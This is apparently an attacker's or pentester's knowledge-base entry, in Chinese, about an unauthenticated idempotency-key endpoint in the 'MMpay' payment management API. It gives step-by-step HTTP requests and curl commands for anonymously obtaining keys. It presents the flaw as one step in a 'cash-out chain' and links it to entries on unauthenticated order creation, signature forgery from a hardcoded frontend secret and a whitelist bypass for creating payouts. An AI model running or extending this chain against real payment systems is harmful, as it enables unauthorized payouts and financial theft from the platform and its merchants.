# dapi /v1/IdempotentKey/generateIdempotentKey 未授权签发幂等键（漏配登录中间件）

## 定位与价值
MMpay 支付管理系统的业务 API（真域名从前端根路径 /config.json 的 api 字段取得）。`POST /v1/IdempotentKey/generateIdempotentKey` 不在 20009 登录中间件覆盖范围内，匿名即可签发幂等键。

该端点是前端 /v1/CashPayout/createMmpayPayout（代付出款创建）流程的前置步骤（前端 chunk payout-B1G3gK7j.js：先取幂等键 → 再创建代付单）。单独危害低（仅发号、无资金/数据写），价值在于：
1. 证明「漏挂登录中间件」的命名空间不止 /v1/Payment/*（同目标同类漏配另见 KB mmpay-dapi-payment-middleware-missing-unauth-createorder-tri）；
2. 出款链的前置条件已可匿名就绪——一旦经其它途径（低权商户会话 / 300087 白名单绕过 / Open 签名伪造）获得 CashPayout 调用权，幂等键不再是障碍。

证伪条件：若该端点本就设计为公开（Open API 调用方无会话取号），则不构成漏洞，仅为设计缺陷信号。

## 前置条件
- 能访问 <API_HOST> 的网络（域名取前端 /config.json 的 api 字段，不要猜）
- 无需任何账号 / 会话 / 签名（无 Cookie、无 Authorization、无 sessionid 头）
- 本机有系统代理时建议直连（curl --noproxy '*' 或等效），避免代理页污染判据

## 复现步骤

### 1) 判据 A：空 body 返回业务校验错误而非 20009（证明已穿过登录中间件）
```
POST /v1/IdempotentKey/generateIdempotentKey HTTP/1.1
Host: <API_HOST>
Content-Type: application/json
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36

{}
```
期望：HTTP 200 `{"code":51,"msg":"业务类型不能为空"}` —— 业务层参数校验错误而非 20009，说明请求已穿过登录中间件进入 handler。

curl 形式：
```
curl -sk --noproxy '*' -X POST 'https://<API_HOST>/v1/IdempotentKey/generateIdempotentKey' \
  -H 'Content-Type: application/json' -H 'User-Agent: Mozilla/5.0' -d '{}'
```

### 2) 判据 B：带 bizType 即匿名成功签发出款所需幂等键
```
POST /v1/IdempotentKey/generateIdempotentKey HTTP/1.1
Host: <API_HOST>
Content-Type: application/json

{"bizType":"__probe__"}
```
期望：HTTP 200
```json
{"code":0,"data":{"idempotentKey":"5aacfab1-0fa5-4a90-b287-399921f3a8b3","expiresAt":1794423056}}
```
（实测回显示例：code=0 + UUID 幂等键 + expiresAt unix 时间戳。）

curl 形式：
```
curl -sk --noproxy '*' -X POST 'https://<API_HOST>/v1/IdempotentKey/generateIdempotentKey' \
  -H 'Content-Type: application/json' -d '{"bizType":"__probe__"}'
```

### 3) 对照：20009 登录中间件在其它管理组正常生效（证明属漏配而非全站无鉴权）
```
POST /v1/AdminUser/getMerchantUserList HTTP/1.1
Host: <API_HOST>
Content-Type: application/json

{"page":1,"pagesize":20}
```
期望：HTTP 200 `{"code":20009,"msg":"未登录或登录超时","data":null}`

## 判据汇总
- 空 body → code=51（业务校验）而非 code=20009（登录校验）= 该端点未挂登录中间件
- 带 bizType → code=0 且返回 idempotentKey UUID + expiresAt = 匿名签发成功
- 同法打 /v1/AdminUser/* → code=20009 = 对照成立，IdempotentKey 属漏配组

## 失败常见原因
- 返回 code=20009：端点已被纳入登录中间件（修补/环境不同），本条不再成立
- 返回代理页/HTML：本机系统代理污染响应，用 --noproxy '*' 直连重试
- 404/405：API 域猜错，先从前端 /config.json 取真实 api 字段
- 返回 51 以外的业务错误码：检查 Content-Type: application/json 与 body 是否合法 JSON

## 关联条目（同目标出金链拼图）
- mmpay-dapi-payment-middleware-missing-unauth-createorder-tri：/v1/Payment/* 同类漏配，匿名可 CreateOrder/triggerNotification/List
- mmpay-openapi-frontend-hardcoded-appid-secret-forge-signatur：前端硬编码 appid+签名密钥 → 离线伪造 /v1/Open/* 签名（createPayout）
- mmpay-dapi-configdata-getdata-unauth-dispatch-system-setting：匿名读派单/风控配置
- 出款链顺序：本端点（匿名取幂等键）→ /v1/CashPayout/createMmpayPayout（仍需 CashPayout 调用权：低权商户会话 / 300087 白名单绕过 / Open 签名）

## 原始记录
2026-11-12 本机 macOS，python3 requests（经平台代理）实测，i25735/sweep2.py，输出存 i25735/sweep_out.jsonl / sweep2_out.jsonl（code 计数 95×20009、19×65、IdempotentKey 51→0）。